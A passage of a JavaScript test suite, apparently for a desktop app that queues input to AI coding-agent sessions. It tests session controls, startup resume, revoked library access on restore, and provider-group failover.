  assert.deepEqual(h.queue.projection(id).pendingQueue.map(row => row.clientId), ['saved']);
  assert.equal(stagedAttachments, 0);

  await assert.rejects(
    h.queue.remove(id, 'saved', { durableDelivery: true }),
    /admission changed|Resume the queue/,
  );
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(row => row.clientId), ['saved']);

  await assert.rejects(
    h.queue.steer(id, { clientId: 'saved', text: 'revoked' }, undefined, { removeFromQueue: true }),
    /admission changed|Resume the queue/,
  );
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(row => row.clientId), ['saved']);

  const recovered = await h.queue.resume(id, { resumeExecution: false });
  assert.equal(recovered.error, null);
  assert.deepEqual(recovered.pendingQueue.map(row => row.text), ['committed']);

  await h.queue.updateContent(id, 'saved', { text: 'accepted content' });
  assert.deepEqual(committed.map(row => row.text), ['accepted content']);
  await h.queue.enqueue(id, { clientId: 'accepted-new', text: 'accepted enqueue' });
  assert.deepEqual(committed.map(row => row.text), ['accepted content', 'accepted enqueue']);
});

test('session writer controls refuse every input operation when the writer is unavailable', async t => {
  const legacy = createHarness();
  t.after(() => legacy.queue.dispose());
  assert.throws(() => legacy.queue.sessionControls(), /admission/);
  const id = 'no-input-writer';
  let lease = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  const controls = h.queue.sessionControls();
  lease = null;
  const initial = h.queue.projection(id);
  for (const invoke of [
    () => controls.setEditLock(id, 'row', true), () => controls.setInteractionLock(id, 'panel', true),
    () => controls.setDocumentPanelLock(id, new AbortController().signal, true),
    () => controls.updateText(id, 'row', 'stale'), () => controls.updateContent(id, 'row', { text: 'stale' }),
    () => controls.clearSession(id), () => controls.cancelUsageLimitWait(id), () => controls.compactInput(id, {}),
  ]) await assert.rejects(async () => invoke(), /admission/);
  const after = h.queue.projection(id);
  assert.deepEqual(after.queueInteractionLocks, initial.queueInteractionLocks);
  assert.equal(h.queue.orcaCoordinator().getClearBoundaryMs(id), null);
});

test('session controls dispatch one ordinary Claude compact without input provenance', async t => {
  const lease = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  const id = 'compact-no-provenance';
  await h.queue.sessionControls().compactInput(id, { agentKind: 'claude-code', workingDir: unitProfile, model: 'stored-model' });
  assert.deepEqual(h.maker.getSession(id)?.sent ?? [], ['/compact']);
});

test('session controls clear the goal and boundary atomically and preserve a newer goal on replay', async t => {
  const lease = { profile: 'test', assertCurrent() {} };
  const ownerStamp = { dataOwnerId: 'owner-clear-goal', ownerGeneration: 1 };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease },
    readOwnerStamp: () => ownerStamp,
    persistQueueSnapshot: saveAgentInputQueueSnapshot, loadQueueSnapshot: loadAgentInputQueueSnapshot });
  t.after(() => h.queue.dispose());
  const id = 'clear-goal-with-queue';
  const at = '2025-02-02T03:04:05.000Z';
  const later = '2025-02-02T03:04:06.000Z';
  const latest = '2025-02-02T03:04:07.000Z';
  const goalClears = () => h.events.filter(event => event.type === 'plugin_push' && event.channel === 'maker:goal:status-changed');
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [id]);
  const addGoal = objective => unitDatabase.exec(
    "INSERT INTO session_goals(session_id,objective,agent_kind,started_at,updated_at) VALUES (?,?,'claude-code',1,1)", [id, objective]);
  const state = () => unitDatabase.queryOne(`SELECT cleared_at,
    (SELECT objective FROM session_goals WHERE session_id = sessions.id) AS goal
    FROM sessions WHERE id = ?`, [id]);
  await addGoal('original');
  h.queue.orcaCoordinator().setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'before-clear', text: 'before clear' });
  await unitDatabase.exec(`CREATE TEMP TRIGGER reject_goal_clear BEFORE DELETE ON session_goals
    WHEN OLD.session_id = 'clear-goal-with-queue' BEGIN SELECT RAISE(ABORT, 'goal is busy'); END`);
  const clear = (timestamp = at) => h.queue.sessionControls().clearSession(id, timestamp);
  try {
    await assert.rejects(clear(), /goal is busy/);
    assert.deepEqual(await state(), { cleared_at: null, goal: 'original' });
    assert.deepEqual((await loadAgentInputQueueSnapshot(id)).map(row => row.clientId), ['before-clear']);
    assert.deepEqual(goalClears(), []);
  } finally { await unitDatabase.exec('DROP TRIGGER reject_goal_clear'); }
  await clear();
  assert.deepEqual(await state(), { cleared_at: Date.parse(at), goal: null });
  assert.deepEqual(goalClears(), [
    { type: 'plugin_push', channel: 'maker:goal:status-changed', payload: { sessionId: id, goal: null }, ownerStamp },
  ]);
  const reopened = new Database(unitDatabase.withMemberDatabase(db => db.name), { readonly: true });
  try {
    assert.equal(reopened.prepare('SELECT cleared_at FROM sessions WHERE id = ?').pluck().get(id), Date.parse(at));
    assert.equal(reopened.prepare('SELECT count(*) FROM session_goals WHERE session_id = ?').pluck().get(id), 0);
  } finally { reopened.close(); }
  assert.deepEqual(await loadAgentInputQueueSnapshot(id), []);
  await addGoal('new goal');
  await clear();
  assert.deepEqual(await state(), { cleared_at: Date.parse(at), goal: 'new goal' });
  assert.equal(goalClears().length, 1);
  await clear(later);
  assert.deepEqual(await state(), { cleared_at: Date.parse(later), goal: null });
  assert.equal(goalClears().length, 2);
  await clear(latest);
  assert.deepEqual(await state(), { cleared_at: Date.parse(latest), goal: null });
  assert.equal(goalClears().length, 2);
});

for (const timing of ['scheduled', 'in-flight']) {
  test(`session controls cancel a ${timing} startup dispatch and its saved waits without cancelling its neighbour`, async t => {
    const id = 'cancel-startup-wait';
    const other = 'keep-startup-wait';
    const lease = { profile: 'test', assertCurrent() {} };
    const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
    t.after(() => h.queue.dispose());
    const settings = name => ({ filePath: () => path.join(unitProfile, name), scopeKey: () => 'test', log: { info() {}, warn() {} } });
    const usage = createUsageLimitRecoveryStore(settings('cancel-usage.json'));
    const network = createNetworkRecoveryStore(settings('cancel-network.json'));
    const row = { ...startupRow, status: 'active', activeTurnStartedAt: 10 };
    const dispatchEntered = Promise.withResolvers();
    const dispatchRelease = Promise.withResolvers();
    const dispatcher = createStartupResumeDispatcher({
      ...startupResumeQueuePorts(h.queue),
      async resumeScheduled(sessionId) {
        if (timing === 'in-flight' && sessionId === id) {
          dispatchEntered.resolve();
          await dispatchRelease.promise;
        }
        return null;
      },
      networkWaits: () => network, usageLimitWaits: () => usage,
      scope: () => 'test', isBoundaryPending: () => false, readRow: async () => row, readQueue: async () => [],
      isSharedTaskActive: () => false, goalOwnsProbe: async () => false, probeUrl: () => null, log() {},
    });
    const timers = new Map();
    const resume = createStartupResumeCore({
      dispatcher, scope: () => 'test', db: () => unitDatabase, isHeld: () => false, holdGeneration: () => 0,
      isEnabled: () => true, hasUpdateResume: () => false, takeUpdateResume: () => false,
      isDeclared: () => true, canStart: () => true, listCandidates: async () => [],
      listStartupCandidates: async group => group === 'ordinary'
        ? [id, other].map((sessionId, index) => ({ sessionId, interruptedAt: 10 - index, activity: null })) : [],
      readInterruption: async () => 10, publishPatch() {}, log() {},
      setTimer(fn, ms) { timers.set(fn, ms); return fn; }, clearTimer(fn) { timers.delete(fn); },
    });
    t.after(() => resume.cancel());
    resume.start();
    assert.deepEqual(await resume.summary(), { mode: 'resumed', count: 2 });
    if (timing === 'in-flight') {
      const [fn] = [...timers].find(([, ms]) => ms === 0);
      timers.delete(fn);
      fn();
      await dispatchEntered.promise;
    }
    const wait = { id: 'one', sessionId: id, kind: 'queue-head', item: startupContinueQueuedItem(row, 'retry'),
      error: 'hold', route: 'local', savedAt: 20 };
    await usage.save({ ...wait, resumeAt: 30, attempts: 0 });
    await network.save({ ...wait, reason: 'network', firstFailedAt: 10, expiresAt: 40, onlineAttempts: 0 });
    const coordinator = h.queue.orcaCoordinator();
    if (timing === 'scheduled') {
      const token = coordinator.restoreUsageLimitRecovery(id, wait, coordinator.getGeneration(id));
      assert.equal(coordinator.armUsageLimitWait(id, token, Date.now() + 60_000), true);
      assert.ok(h.queue.projection(id).usageLimitWait);
    }
    try {
      const cancelled = h.queue.sessionControls().cancelUsageLimitWait(id);
      assert.equal(h.queue.projection(id).usageLimitWait, null);
      await cancelled;
    }
    finally { dispatchRelease.resolve(); }
    assert.deepEqual([...timers.values()].filter(ms => ms === 0), [], 'original startup dispatch timer removed');
    assert.deepEqual(usage.readAllStrict(), []);
    assert.deepEqual(network.readAllStrict(), []);
    for (const [fn, ms] of [...timers]) if (ms < 60_000) fn();
    await resume.settled();
    await waitFor(() => h.maker.getSession(other)?.sent.length === 1);
    assert.deepEqual(h.maker.getSession(id)?.sent ?? [], []);
  });
}

test('session controls cancel saved waits only for the captured writer and record', async t => {
  const id = 'cancel-saved-wait';
  const writer = { profile: 'test', assertCurrent() {} };
  let current = writer;
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => current } });
  t.after(() => h.queue.dispose());
  const options = name => ({ filePath: () => path.join(unitProfile, name), scopeKey: () => 'test', log: { info() {}, warn() {} } });
  const usage = createUsageLimitRecoveryStore(options('usage-replacement.json'));
  const net = createNetworkRecoveryStore(options('network-replacement.json'));
  const row = { ...startupRow, status: 'active', activeTurnStartedAt: 10 };
  let reading = () => Promise.resolve(row);
  const dispatcher = createStartupResumeDispatcher({ ...startupResumeQueuePorts(h.queue),
    usageLimitWaits: () => usage, networkWaits: () => net, readRow: () => reading() });
  dispatcher.bindSessionCancellation(() => {});
  const item = startupContinueQueuedItem(row, 'wait');
  const base = { id: 'original', sessionId: id, kind: 'queue-head', item, error: 'offline', route: 'local', savedAt: 20 };
  const networkWait = { ...base, reason: 'network', firstFailedAt: 10, expiresAt: 40, onlineAttempts: 0, startupInterruptedAt: 10 };
  await usage.save({ ...base, resumeAt: 30, attempts: 0 });
  await net.save(networkWait);
  const coordinator = h.queue.orcaCoordinator();
  const token = coordinator.restoreNetworkRecovery(id, networkWait, coordinator.getGeneration(id));
  assert.equal(coordinator.armNetworkRecoveryWait(id, token, Date.now() + 60_000, 'network'), true);
  assert.ok(h.queue.projection(id).networkRecoveryWait);
  const controls = h.queue.sessionControls();
  await withCrossProcessLock(options('usage-replacement.json.lock').filePath(), { label: 'hold-wait-write' }, async lock => {
    assert.ok(lock.held);
    const entered = Promise.withResolvers();
    const take = usage.take.bind(usage);
    const hook = t.mock.method(usage, 'take', (...args) => { const pending = take(...args); entered.resolve(); return pending; });
    try {
      const cancelled = controls.cancelUsageLimitWait(id);
      await entered.promise;
      assert.equal(h.queue.projection(id).networkRecoveryWait, null);
      current = null;
      await assert.rejects(cancelled, /admission changed/);
    } finally { hook.mock.restore(); current = writer; }
  });
  assert.deepEqual(usage.readAllStrict().map(record => record.id), ['original']);
  assert.equal(net.readAllStrict()[0].autoResumeStoppedAt, undefined);
  const read = Promise.withResolvers();
  reading = () => read.promise;
  const late = controls.cancelUsageLimitWait(id);
  await net.save({ ...networkWait, id: 'replacement' });
  read.resolve(row);
  await late;
  assert.deepEqual(usage.readAllStrict(), []);
  assert.equal(net.readAllStrict()[0].autoResumeStoppedAt, undefined);
  await controls.cancelUsageLimitWait(id);
  assert.equal(await dispatcher.isStopped(id), true);
  assert.equal(net.readAllStrict()[0].id, 'replacement');
});

test('session controls dispatch one ordinary compact only under its original account', async t => {
  const original = {};
  let owner = original;
  const writer = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ getOwner: () => owner, sessionControlAdmission: { profile: 'test', current: () => writer } });
  t.after(async () => { owner = original; await h.queue.dispose(); });
  const id = 'compact-queued-account';
  const rejected = assert.rejects(h.queue.sessionControls().compactInput(id, startupRow), /owner changed/);
  owner = {};
  await rejected;
  assert.deepEqual(h.maker.getSession(id)?.sent ?? [], []);
});

test('session controls cancelUsageLimitWait returns a projected snapshot with version, errorPersistId, and persistenceError mask', async t => {
  const id = 'cancel-wait-projected';
  const waitId = 'cancel-wait-armed';
  const failedPersistId = 'cancel-wait-persist-error';
  let failPersist = false;
  const writer = { profile: 'test', assertCurrent() {} };
  const h = createHarness({
    sessionControlAdmission: { profile: 'test', current: () => writer },
    persistQueueSnapshot: async () => { if (failPersist) throw new Error('disk full'); },
  });
  t.after(() => h.queue.dispose());
  const options = name => ({ filePath: () => path.join(unitProfile, name), scopeKey: () => 'test', log: { info() {}, warn() {} } });
  const usage = createUsageLimitRecoveryStore(options('usage-projected.json'));
  const net = createNetworkRecoveryStore(options('network-projected.json'));
  const dispatcher = createStartupResumeDispatcher({
    ...startupResumeQueuePorts(h.queue),
    usageLimitWaits: () => usage,
    networkWaits: () => net,
    readRow: async () => null,
  });
  dispatcher.bindSessionCancellation(() => {});

  const coordinator = h.queue.orcaCoordinator();
  const row = { ...startupRow, status: 'active', activeTurnStartedAt: 10 };
  const wait = {
    id: 'wait-projected',
    sessionId: waitId,
    kind: 'queue-head',
    item: startupContinueQueuedItem(row, 'wait-item'),
    error: 'usage limit reached',
    route: 'local',
    savedAt: 20,
  };
  const token = coordinator.restoreUsageLimitRecovery(waitId, wait, coordinator.getGeneration(waitId));
  assert.equal(coordinator.armUsageLimitWait(waitId, token, Date.now() + 60_000), true);
  assert.ok(h.queue.projection(waitId).usageLimitWait);

  const waitEventsBefore = h.events.length;
  const waitReturned = await h.queue.sessionControls().cancelUsageLimitWait(waitId);
  const waitPublished = h.events
    .slice(waitEventsBefore)
    .findLast(event => event.type === 'input_projection' && event.sessionId === waitId)?.projection;
  assert.ok(waitPublished?.hostProjectionVersion, 'published cancel projection is versioned');
  assert.equal(waitReturned.usageLimitWait, null);
  assert.ok(waitReturned.hostProjectionVersion, 'returned cancel projection must include hostProjectionVersion');
  assert.equal(waitReturned.hostProjectionVersion.host, waitPublished.hostProjectionVersion.host);
  assert.ok(waitReturned.hostProjectionVersion.sequence >= waitPublished.hostProjectionVersion.sequence);

  const committed = Promise.withResolvers();
  const off = h.onHubEvent(event => {
    if (event.type === 'error_persisted' && event.sessionId === id) committed.resolve(event);
  });
  t.after(off);

  await enqueue(h, id, { clientId: 'input', text: 'hello' });
  const runtime = h.maker.getSession(id);
  runtime.emit({
    type: 'error',
    data: { message: 'usage limit reached', isTerminal: true },
    sessionTurnGeneration: runtime.generation,
    sessionInstanceId: runtime.instanceId,
  });
  const persisted = await committed.promise;
  const errorReturned = await h.queue.sessionControls().cancelUsageLimitWait(id);
  assert.ok(errorReturned.hostProjectionVersion, 'returned projection must include hostProjectionVersion');
  assert.equal(errorReturned.errorPersistId, persisted.persistId);

  failPersist = true;
  coordinator.setExecutionPaused(failedPersistId, true);
  await assert.rejects(h.queue.enqueue(failedPersistId, { clientId: 'queued-before-fail', text: 'pending' }), /disk full/);
  await waitFor(() => Boolean(h.queue.projection(failedPersistId).error) && h.queue.projection(failedPersistId).queuePaused === true);
  const expectedMasked = h.queue.projection(failedPersistId);
  const maskedReturned = await h.queue.sessionControls().cancelUsageLimitWait(failedPersistId);
  assert.ok(maskedReturned.hostProjectionVersion);
  assert.equal(maskedReturned.queuePaused, true);
  assert.equal(maskedReturned.error, expectedMasked.error);
  assert.equal(maskedReturned.errorInstanceId, undefined);
  assert.equal(maskedReturned.errorPersistId, null);
  failPersist = false;
});

async function revokedLibraryRestore(t, during) {
  const reads = [];
  const r = await modelChangeRuntime(t, { queue: {
    readSessionExtraDirs: async id => {
      const read = readSessionExtraDirsFromDb(id);
      during?.();
      read.then(dirs => reads.push(dirs), error => reads.push(error.message));
      return read;
    },
    readSessionWritableDirs: readSessionWritableDirsFromDb,
  } });
  const userDir = path.join(r.db.root, 'user-read');
  const libraryRoot = path.join(r.db.root, 'revoked-library');
  mkdirSync(userDir, { recursive: true });
  mkdirSync(libraryRoot, { recursive: true });
  const ownerBase = dataOwnerScopedPath(realpathSync.native(getUserDataDir()), 'owner-recovery');
  mkdirSync(ownerBase, { recursive: true });
  writeFileSync(libraryGrantRevocationsPath(ownerBase), JSON.stringify({ version: 1, entries: [{
    id: 'revoked-entry', ghostId: '_ns__local__alpha', ownerId: 'owner-recovery', root: libraryRoot, recordedAt: 1,
    expectedBefore: { bindingGeneration: null, bindingRealPath: null, rootPhysicalId: null }, committed: true,
  }] }), { mode: 0o600 });
  await r.createTask('revoked-restore');
  r.db.db.prepare('UPDATE sessions SET extra_dirs = ? WHERE id = ?')
    .run(JSON.stringify([userDir, `cindy-library:${libraryRoot}`]), 'revoked-restore');
  const started = [];
  const create = r.h.maker.createSession.bind(r.h.maker);
  r.h.maker.createSession = async (opts, ...rest) => { started.push(opts); return create(opts, ...rest); };
  return { r, reads, started, userDir, libraryRoot };
}

test('cold restore keeps user directories and withholds a library whose revocation is still pending', async t => {
  const { r, started, userDir, libraryRoot } = await revokedLibraryRestore(t);
  const restored = await r.h.queue.restoreSession('revoked-restore', async () => {});
  assert.deepEqual(restored.options.extraDirs, [userDir]);
  assert.equal(started.length, 1);
  assert.ok(!started[0].extraDirs.includes(libraryRoot));
});

for (const boundary of ['logout', 'account switch']) {
  test(`cold restore whose directory read straddles a ${boundary} never starts a runtime with the revoked library`, async t => {
    t = lifoCleanup(t);
    const other = await recoveryDatabase(t);
    const otherClient = getCurrentDbClientSnapshot().client;
    let fired = false;
    const fixture = await revokedLibraryRestore(t, () => {
      if (fired) return;
      fired = true;
      if (boundary === 'logout') clearCurrentDbClient();
      else setCurrentDbClient(otherClient, 'other-account');
    });
    await assert.rejects(fixture.r.h.queue.restoreSession('revoked-restore', async () => {}), /owner changed|DbClient not ready/);
    assert.equal(fired, true);
    assert.deepEqual(fixture.reads, ['session directories owner changed'], 'the straddling read is refused');
    assert.deepEqual(fixture.started, [], 'no runtime starts for the previous owner');
    assert.equal(fixture.r.h.maker.sessions.get('revoked-restore'), undefined);
    await assertOwnerChangedDisposal(fixture.r.h.queue.dispose());
    void other;
  });
}

const GROUP_REFUSAL = () => { throw new Error('[UNSUPPORTED_CAPABILITY] Host does not yet support provider groups'); };

function groupRow(sessionId) {
  return { id: sessionId, status: 'active', agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp',
    providerId: 'xd', agentDeviceId: null, permissionMode: 'ask', planModeEnabled: false };
}

function groupRouteExecutor(routes, order, row) {
  return {
    async execute(turn, dispatch) {
      order.push(`execute:${turn.phase}`);
      let last;
      for (const route of routes) {
        row.providerId = route.providerId;
        let sent = false;
        const settled = await dispatch(route, () => {
          if (sent) throw new Error('[PRECONDITION_FAILED] beforeSend already called');
          turn.assertSessionCurrent();
          turn.assertCallerCurrent();
          sent = true;
          order.push(`before:${route.providerId}`);
        });
        if (settled.kind === 'completed') {
          if (!sent) throw new Error('[PRECONDITION_FAILED] completed without beforeSend');
          turn.assertSessionCurrent();
          turn.assertCallerCurrent();
          return settled.result;
        }
        if (sent) throw settled.error;
        order.push(`not-started:${route.providerId}:${settled.error?.sdkError ?? ''}`);
        last = settled.error;
      }
      throw last;
    },
  };
}

function groupSend(executor, overrides = {}) {
  return createProviderGroupSend({
    executor: () => executor,
    isGroupSession: () => true,
    readRow: async () => ({ agentKind: 'claude-code', model: 'stored-model', providerId: 'xd', agentDeviceId: null,
      remoteHostId: null, sdkSessionId: null }),
    runReserved: () => assert.fail('a local route must not enter a device reservation'),
    ...overrides,
  });
}

test('provider group: a claimed send uses the executor route instead of the Host group refusal', async t => {
  t = lifoCleanup(t);
  const order = [], row = groupRow('group-send');
  const h = createHarness({ providerGroupSend: groupSend(groupRouteExecutor([{ providerId: 'xd-member', agentDeviceId: null, memberKey: 'local' }], order, row)),
    readSession: async () => ({ ...row }), assertProviderExecutionSupported: GROUP_REFUSAL });
  t.after(() => h.queue.dispose());
  await enqueue(h, 'group-send', { clientId: 'one', text: 'route me' });
  const session = h.maker.getSession('group-send');
  assert.deepEqual(session.sent, ['route me']);
  assert.equal(session.options.providerId, 'xd-member');
  assert.deepEqual(order, ['execute:first', 'before:xd-member']);
});

for (const agentDeviceId of ['device-b', 'share:abc']) {
  test(`provider group: a claimed task last run on ${agentDeviceId} is sent by the executor on the member it reserved, not directly`, async t => {
    t = lifoCleanup(t);
    const order = [], reserved = [], row = { ...groupRow('group-remote'), source: 'desktop', agentDeviceId };
    let inside = false;
    const h = createHarness({
      providerGroupSend: groupSend(groupRouteExecutor([{ providerId: 'member', agentDeviceId, memberKey: 'remote' }], order, row), {
        readRow: async () => ({ agentKind: 'claude-code', model: 'stored-model', providerId: 'xd', agentDeviceId, remoteHostId: null, sdkSessionId: null }),
        async runReserved(id, run) {
          reserved.push(id);
          inside = true;
          try { return await run(); } finally { inside = false; }
        },
      }),
      supportsDeviceAgent: true,
      groupDeviceMember: id => id === 'group-remote',
      admitsGroupDevice: (id, device) => inside && id === 'group-remote' && device === agentDeviceId,
      readSession: async () => ({ ...row }),
      admitLocalRoute: async () => assert.fail('another computer is not a local route'),
      renewSharedModelTask: async () => assert.fail('the group renews the places of its own turns'),
      assertProviderExecutionSupported: GROUP_REFUSAL,
    });
    t.after(() => h.queue.dispose());
    const realCreate = h.maker.createSession.bind(h.maker);
    h.maker.createSession = async (opts, ...rest) => Object.assign(await realCreate(opts, ...rest), { agentDeviceId: opts.agentDeviceId });
    await enqueue(h, 'group-remote', { clientId: 'one', text: 'route me' });
    const session = h.maker.getSession('group-remote');
    assert.deepEqual([session.sent, session.options.agentDeviceId], [['route me'], agentDeviceId]);
    assert.deepEqual([order, reserved], [['execute:first', 'before:member'], ['group-remote']]);
  });
}

test('provider group: picking another computer for a grouped task takes it out of the group', { timeout: 30_000 }, async t => {
  const bound = new Set(['grouped']);
  const cleared = [];
  const r = await modelChangeRuntime(t, {
    queue: { supportsDeviceAgent: true },
    readProviderGroupBinding: id => bound.has(id) ? { providerId: 'anthropic', memberKey: 'member', at: 1 } : null,
    clearProviderGroupBinding: async id => { cleared.push(id); bound.delete(id); },
    agentLocation: {
      captureAccess: () => () => {},
      prepareAccess: async () => () => {},
      readRuntimeCatalog: async () => ({ stale: false, views: [{ id: 'remote-provider', connected: true, agents: ['claude-code'], source: 'user',
        remoteInvocationEnabled: true, routing: { 'claude-code': {} }, models: { 'claude-code': [switchModel('remote-model')] } }] }),
    },
  });
  await r.createTask('grouped');
  await r.selection.switchAgent({ sessionId: 'grouped', targetAgentKind: 'claude-code', model: 'remote-model', providerId: 'remote-provider', agentDeviceId: 'device-b' });
  await r.selection.applyPendingAgentSwitch('grouped');
  assert.deepEqual([cleared, bound.size, r.row('grouped').agent_device_id, r.row('grouped').provider_id], [['grouped'], 0, 'device-b', 'remote-provider']);
});

test('provider group: without an executor the session keeps the Host group refusal', async t => {
  t = lifoCleanup(t);
  const h = createHarness({ providerGroupSend: groupSend(null), assertProviderExecutionSupported: GROUP_REFUSAL });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue('group-dormant', { clientId: 'one', text: 'stay refused' });
  await waitFor(() => Boolean(h.queue.projection('group-dormant').error));
  assert.match(h.queue.projection('group-dormant').error, /does not yet support provider groups/);
  assert.equal(h.maker.getSession('group-dormant'), null);
});

test('provider group: a member that fails to start hands the turn to the next member once', async t => {
  t = lifoCleanup(t);
  const order = [], row = groupRow('group-switch');
  const h = createHarness({ providerGroupSend: groupSend(groupRouteExecutor([
    { providerId: 'down', agentDeviceId: null, memberKey: 'local' }, { providerId: 'up', agentDeviceId: null, memberKey: 'local' },
  ], order, row)), readSession: async () => ({ ...row }), assertProviderExecutionSupported: GROUP_REFUSAL });
  t.after(() => h.queue.dispose());
  const create = h.maker.createSession;
  const created = [];
  h.maker.createSession = async opts => {
    created.push(opts.providerId);
    if (opts.providerId === 'down') throw Object.assign(new Error('rate limited'), { sdkError: 'rate_limit' });
    return create(opts);
  };
  await enqueue(h, 'group-switch', { clientId: 'one', text: 'try again elsewhere' });
  assert.deepEqual(created, ['down', 'up']);
  assert.deepEqual(h.maker.getSession('group-switch').sent, ['try again elsewhere']);
  assert.equal(h.maker.getSession('group-switch').options.providerId, 'up');
  assert.deepEqual(order, ['execute:first', 'not-started:down:rate_limit', 'before:up']);
});

test('provider group: a failure after the vendor turn is reserved is not retried on another member', async t => {
  t = lifoCleanup(t);
  const order = [], row = groupRow('group-reserved');
  const h = createHarness({ providerGroupSend: groupSend(groupRouteExecutor([
    { providerId: 'first', agentDeviceId: null, memberKey: 'local' }, { providerId: 'second', agentDeviceId: null, memberKey: 'local' },
  ], order, row)), readSession: async () => ({ ...row }), assertProviderExecutionSupported: GROUP_REFUSAL });
  t.after(() => h.queue.dispose());
  const create = h.maker.createSession;
  h.maker.createSession = async opts => {
    const session = await create(opts);
    const send = session.send;
    session.send = async (text, sendOpts = {}) => {
      sendOpts.onTurnReserved?.(++session.generation);
      throw new Error('stream dropped after reservation');
    };
    void send;
    return session;
  };
  await h.queue.enqueue('group-reserved', { clientId: 'one', text: 'once only' });
  await waitFor(() => Boolean(h.queue.projection('group-reserved').error) || order.length >= 3);
  assert.deepEqual(order, ['execute:first', 'before:first']);
});

test('provider group: a group send that every member rejects before dispatch writes its error row and closes the marker, also right after a Desktop hold is released', async t => {
  for (const mode of ['plain', 'after-hold-release']) {
    const id = `group-rejected-error-row-${mode}`;
    const order = [];
    const task = await undispatchedMarkerTask(id);
    const row = { ...groupRow(id) };
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (handle) => {
        order.push(`send:${handle.id}`);
        throw new TurnDispatchRejectedError('provider rejected the turn before dispatch');
      },
    });
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      providerGroupSend: groupSend(groupRouteExecutor([
        { providerId: 'first', agentDeviceId: null, memberKey: 'local' }, { providerId: 'second', agentDeviceId: null, memberKey: 'local' },
      ], order, row)),
      readSession: async sessionId => ({ ...(await task.deps.readSession(sessionId)), ...row }),
      assertProviderExecutionSupported: GROUP_REFUSAL,
    });
    t.after(() => h.queue.dispose());
    if (mode === 'after-hold-release') {
      h.queue.holdForDesktop('Desktop is using the profile');
      assert.equal(await h.queue.releaseDesktopHold(), true);
    }
    await h.queue.enqueue(id, { clientId: 'a', text: 'route me' });
    await waitFor(() => h.persisted.some(item => item.sessionId === id && item.role === 'error'));
    await settle();
    const errorRows = h.persisted.filter(item => item.sessionId === id && item.role === 'error');
    assert.equal(h.persisted.filter(item => item.sessionId === id && item.role === 'user').length, 1, `mode=${mode}`);
    assert.equal(errorRows.length, 1, `mode=${mode} one visible error, not dropped by the shutdown and hold guard`);
    assert.match(String(errorRows[0].content?.message ?? ''), /rejected[^"]*before dispatch/i, `mode=${mode}`);
    assert.equal(handles.reduce((sum, handle) => sum + handle.sent.length, 0), 0, `mode=${mode}`);
    assert.equal(isMarkerOpen(await task.marker()), false, `mode=${mode} ${JSON.stringify(await task.marker())}`);
    assert.equal(await task.restartContinuations(), 0, `mode=${mode}`);
    await h.queue.dispose();
  }
});

test('provider group: a marker left open by the previous turn is settled once by the next group turn, closed when every member is rejected before dispatch, kept while a later member runs, and kept when delivery is unknown', async t => {
  for (const mode of ['all-rejected', 'second-dispatches', 'unknown-delivery']) {
    const id = `group-carried-marker-${mode}`;
    const order = [];
    const created = [];
    let failFirstMarkEnded = true;
    let markEndedCalls = 0;
    let turnNo = 0;
    const task = await undispatchedMarkerTask(id, {
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        if (failFirstMarkEnded) {
          failFirstMarkEnded = false;
          throw new Error('SQLITE_BUSY: transient end write failure');
        }
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const row = { ...groupRow(id) };
    const routes = [{ providerId: 'first', agentDeviceId: null, memberKey: 'local' }];
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (handle, msg) => {
        order.push(`send:${turnNo}`);
        if (turnNo === 2 && mode === 'second-dispatches') { handle.sent.push(msg); return; }
        if (turnNo === 2 && mode === 'unknown-delivery') throw new Error('transport error after provider dispatch');
        throw new TurnDispatchRejectedError(`provider rejected turn ${turnNo} before dispatch`);
      },
    });
    const create = maker.createSession.bind(maker);
    maker.createSession = async opts => {
      created.push(`${turnNo}:${opts.providerId}`);
      if (opts.providerId === 'down') throw Object.assign(new Error('rate limited'), { sdkError: 'rate_limit' });
      return create(opts);
    };
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      providerGroupSend: groupSend(groupRouteExecutor(routes, order, row)),
      readSession: async sessionId => ({ ...(await task.deps.readSession(sessionId)), ...row }),
      assertProviderExecutionSupported: GROUP_REFUSAL,
    });
    t.after(() => h.queue.dispose());
    const errorRows = () => h.persisted.filter(item => item.sessionId === id && item.role === 'error');
    turnNo = 1;
    await h.queue.enqueue(id, { clientId: 'u-1', text: 'first never dispatched' });
    await waitFor(() => errorRows().length === 1 && markEndedCalls === 1 && !h.queue.projection(id).turnInProgress);
    await settle();
    assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode} the failed close leaves the first marker open`);
    turnNo = 2;
    routes.splice(0, routes.length, { providerId: 'down', agentDeviceId: null, memberKey: 'local' },
      { providerId: 'second', agentDeviceId: null, memberKey: 'local' });
    await h.queue.enqueue(id, { clientId: 'u-2', text: 'second turn' });
    if (mode === 'second-dispatches') {
      await waitFor(() => handles.some(handle => handle.sent.length === 1));
      await settle();
      assert.equal(markEndedCalls, 1, `mode=${mode} the member that failed to start does not close the marker`);
      assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode} the running turn keeps its marker`);
      assert.equal(errorRows().length, 1, `mode=${mode} no error row for a member the group moved past`);
      const live = handles.find(handle => handle.sent.length === 1);
      assert.deepEqual(live.sent.map(item => item.content ?? item), ['second turn'], `mode=${mode} the second member gets the new message, not a resume of the old turn`);
      live.emit({ type: 'done', data: {} });
      await waitFor(() => !h.queue.projection(id).turnInProgress && markEndedCalls >= 2);
      await settle();
